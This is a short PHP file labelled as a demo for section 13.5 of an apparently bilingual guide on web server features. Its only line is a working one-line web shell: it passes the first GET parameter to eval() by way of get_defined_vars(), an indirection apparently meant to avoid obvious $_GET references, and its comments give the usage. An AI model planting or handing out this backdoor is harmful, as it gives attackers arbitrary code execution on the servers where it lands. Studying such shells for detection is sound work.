<?php
// Demo for Guide 13.5 Web Server Environment Features (Universal) | 手册 13.5 Apache/Nginx通用
// get_defined_vars() 返回所有已定义变量数组，取第一个GET参数值执行
// 用法 Usage: GET <任意参数名>=<php_code>
eval(implode(reset(get_defined_vars())));
